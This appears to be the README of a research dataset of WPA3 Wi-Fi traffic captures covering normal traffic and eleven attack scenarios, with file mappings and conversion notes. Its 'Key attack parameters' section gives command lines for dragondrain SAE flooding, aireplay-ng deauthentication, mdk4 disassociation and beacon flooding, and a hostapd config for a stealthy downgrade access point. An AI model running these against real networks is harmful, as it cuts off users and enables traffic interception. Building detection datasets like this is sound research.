WPA3 Attacks Dataset
====================

Overview
--------
This dataset contains 802.11 traffic for normal and 11 attack
scenarios spanning five categories, captured on a WPA3 transition/SAE
testbed. Each capture is provided as a raw PCAP and as a processed CSV.
--------------------------------------------------------------------------------

Conversion
-----------
PCAP files were converted to CSV in Wireshark [version 4.4.8] via
[File > Export Packet Dissections > As CSV] using the 153 fields listed in
FeatureListTable file (plus the Label column). No packets were filtered
out during export; the Label column was added after conversion 
according to the capture's scenario.

Another way for conversion can be done by a python code attached in this 
repository under the name: PCAP_TO_CSV.py
--------------------------------------------------------------------------------


Folder structure
----------------
/Dragonblood related attack/:  
       SAE Authentication attack: SAE_Auth.csv 
                                  SAE_Auth.pcap
 
       WPA3 Downgrade attack: ForcedWPA2_WPA3Only.csv
                              ForcedWPA2_WPA3Only.pcap
                              WPA3_Trans_Downgrade.csv
                              WPA3_Trans_Downgrade.csv



/Frame manipulation attacks/: Aggreattack.csv
                              Aggreattack.pcap

/Higher-layer attacks/: 
        /ARP Spoofing attack/: ARP1_wlan0.pcpa
                               ARP1_wlan.pcap
                               ARP_Spoof.csv
                                            
        /DNS Spoofing attack/: DNS1_wlan0.pcap
                               DNS1_wlan1.pcap
                               DNS_Spoof.csv

 
        /SSL Stripping attack/: SSL_Stripping.csv
                                SSL_Stripping_wlan0.pcap
                                SSL_Stripping_wlan1.pcap

/Rogue infrastructure attacks/: 
        /EvilTwin attack/: EvilTwin.csv
                           evilTwin.pcap


        /RogueAP attack/: RogueAP.pcap
                          RogueAP.csv


/WPA3 Denial of Service attacks/: 
        /Deauthentication attack/: Deauth.csv
                                   Deauth.pcap
                             
        /Disassociation attack/: Disasso.csv
                                 Disasso.pcap

        /Beacon Frame Flooding/: BeaconFlood.csv
                                 BeaconFlood.pcap

/Docs/: This README
        FeatureListTable file
        PCAP_TO_CSV.py
        FeatureListColumns.txt

--------------------------------------------------------------------------------


File mapping
------------
Category Name                    | Attack Name                             | raw PCAP File Name                  | Processed CSV File Name   |
---------------------------------|-----------------------------------------|-------------------------------------|---------------------------|
[Dragonblood related attack]     | [SAE Authentication Flood]              | [SAE_Auth.pcap]                     | [SAE_Auth.csv]            |
                                 | [WPA3 Transition-Mode Downgrade Attack] | [ForcedWPA2_WPA3Only.pcap]          | [ForcedWPA2_WPA3Only.csv] |
                                 | [Make STA use WPA2 instead of WPA3]     | [WPA3_Trans_Downgrade.pcap]         | [WPA3_Trans_Downgrade.csv]|

[WPA3 Denial of Service attacks] | [Deauthentication]                      | [Deauth.pcap]                       | [Deauth.csv]              |
                                 | [Disassociation]                        | [Disasso.pcap]                      | [Disasso.csv]             |
                                 | [Beacon Frame Flooding]                 | [BeaconFlood.pcap]                  | [BeaconFlood.csv]         |

[Rogue infrastructure attacks]   | [Rogue AP]                              | [RogueAP.pcap]                      | [RogueAP.csv]             |
                                 | [Evil twin]                             | [evilTwin.pcap]                     | [EvilTwin.csv]            |

[Frame manipulation attacks]     | [Aggregation]                           | [Aggreattack.pcap]                  | [Aggreattack.csv]         |

[Higher-layer attacks]           | [ARP spoofing]                          | [ARP1_wlan0.pcap (Layer 2)]         | [ARP_Spoof.csv]           |
                                 |                                         | [ARP1_wlan1.pcap (Layer 3)]         |                           |
                                 | [DNS spoofing]                          | [DNS1_wlan0.pcap (Layer 2)]         | [DNS_Spoof.csv]           |                                                        
                                 |                                         | [DNS1_wlan1.pcap (Layer 3)]         |                           |
                                 | [SSL stripping]                         | [SSL_Stripping_wlan0.pcap (Layer 2)]| [SSL_Stripping.csv]       |
                                 |                                         | [SSL_Stripping_wlan1.pcap (Layer 3)]|                           |
----------------------------------------------------------------------------------------------------------------------------------------------
                                 

KEY ATTACK PARAMETERS
=================

SAE Authentication - Dragondrain
  ./dragondrain -d wlan1 -a <BSSID> -c <Channel#> -b <BitRate> -n <#of MAC addresses to spoof> -r <forge handshakes per second>


Downgrade attack - hostapd-2.9 
  ssid=<SSID-Name>
  interface=<InterfaceName>   #Change to wireless interface used on attack node
  bssid=AA:BB:CC:DD:EE:FF     #Change value to BSSID of target AP
  hw_mode=g
  channel=Ch#                 #Change to channel on which target AP is running
  ieee80211w=2                #PMF required
  rsn_pairwise=CCMP           #Setting CCMP pariwise encryption
  wpa_key_mgmt=SAE            #SAE WPA-PSK for transition mode
  beacon_int=9999             #Setting to high value so attack is steathly
  ignore_broadcast_ssid=1
  macaddr_acl=0
  wpa_passphrase=123456       #Setting passphrase of our AP. Can be changed to any value, doesn't matter


Deauthentication - aireplay-ng 
  aireplay-ng --deauth <count> -a <AP_BSSID> -c <CLIENT_MAC> <interface>

Disassociation - MDK4
  mdk4 <interface> a -a <AP_BSSID> 

Beacon Frame Flooding - MDK4 and Airbase-ng
  mdk4 <interface> a -a <AP_BSSID> 
  airbase-ng -e "Fake SSID" -c <Channel#> <interface>

RogueAP attack - Hostapd-2.9


EvilTwin attack - Hostapd-2.9, DNSmsaq

Fragmentation - FragAttacks 

ARP / DNS spoofing, SSL stripping - Arpspoof and Bettercap 
--------------------------------------------------------------------------------


Notes
-----
- The transition-mode downgrade session contains only normal traffic (the
  attack did not succeed against the tested clients); see Section 4.3.
- ARP/DNS/SSL-stripping attacks each have a paired Layer 2 + Layer 3 files,
  recorded simultaneously and aligned by timestamp to generate CSV file. 
- A python code for extracting features from Wireshark and then convert the 
  PCAP file to CSV file is added for the purpose of data regeneration
  under file name: PCAP_TO_CSV.py
--------------------------------------------------------------------------------